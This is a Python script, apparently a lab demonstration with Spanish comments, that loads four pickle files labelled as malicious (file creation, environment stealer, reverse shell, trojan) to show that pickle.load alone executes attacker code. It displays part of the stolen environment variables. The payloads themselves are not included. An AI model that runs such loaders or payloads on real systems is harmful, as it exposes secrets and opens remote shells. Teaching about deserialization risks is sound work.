import pickle
import os
import json

print("=" * 60)
print("SIMULACION: Victima cargando modelos descargados")
print("=" * 60)


# ----- PAYLOAD 1: File Creation -----
print("\n[*] Cargando malicious_file_creation.pkl...")
print(f"    /tmp/pwned.txt existe ANTES? {os.path.exists('/tmp/pwned.txt')}")

with open("malicious_file_creation.pkl", "rb") as f:
    obj = pickle.load(f)  # El payload se ejecuta ACA

print(f"    /tmp/pwned.txt existe DESPUES? {os.path.exists('/tmp/pwned.txt')}")
if os.path.exists("/tmp/pwned.txt"):
    with open("/tmp/pwned.txt", "r") as f:
        print(f"    Contenido: {f.read().strip()}")


# ----- PAYLOAD 2: Env Stealer -----
print("\n[*] Cargando malicious_env_stealer.pkl...")
print(f"    /tmp/stolen_env.json existe ANTES? {os.path.exists('/tmp/stolen_env.json')}")

with open("malicious_env_stealer.pkl", "rb") as f:
    obj = pickle.load(f)  # El payload se ejecuta ACA

print(f"    /tmp/stolen_env.json existe DESPUES? {os.path.exists('/tmp/stolen_env.json')}")
if os.path.exists("/tmp/stolen_env.json"):
    with open("/tmp/stolen_env.json", "r") as f:
        env_data = json.load(f)
        print(f"    Variables robadas: {len(env_data)}")
        for i, key in enumerate(list(env_data.keys())[:5]):
            print(f"      {key} = {env_data[key][:50]}...")
        print(f"      ... y {len(env_data) - 5} mas")


# ----- PAYLOAD 3: Reverse Shell -----
print("\n[*] Cargando malicious_reverse_shell.pkl...")

with open("malicious_reverse_shell.pkl", "rb") as f:
    obj = pickle.load(f)  # El payload se ejecuta ACA

print("    (el output del intento de conexion sale arriba)")


# ----- PAYLOAD 4: Trojan Model -----
print("\n[*] Cargando malicious_trojan_model.pkl...")
print(f"    /tmp/trojan.txt existe ANTES? {os.path.exists('/tmp/trojan.txt')}")

with open("malicious_trojan_model.pkl", "rb") as f:
    obj = pickle.load(f)  # El payload se ejecuta ACA

print(f"    /tmp/trojan.txt existe DESPUES? {os.path.exists('/tmp/trojan.txt')}")
if os.path.exists("/tmp/trojan.txt"):
    with open("/tmp/trojan.txt", "r") as f:
        print(f"    Contenido: {f.read().strip()}")


# ----- RESUMEN -----
print("\n" + "=" * 60)
print("RESUMEN: Archivos creados por los payloads")
print("=" * 60)
for path in ["/tmp/pwned.txt", "/tmp/stolen_env.json", "/tmp/trojan.txt"]:
    existe = os.path.exists(path)
    print(f"  {path}: {'CREADO por el payload' if existe else 'no encontrado'}")

print("\n[!] Todo esto paso SOLO por hacer pickle.load()")
print("[!] La victima nunca ejecuto codigo conscientemente")
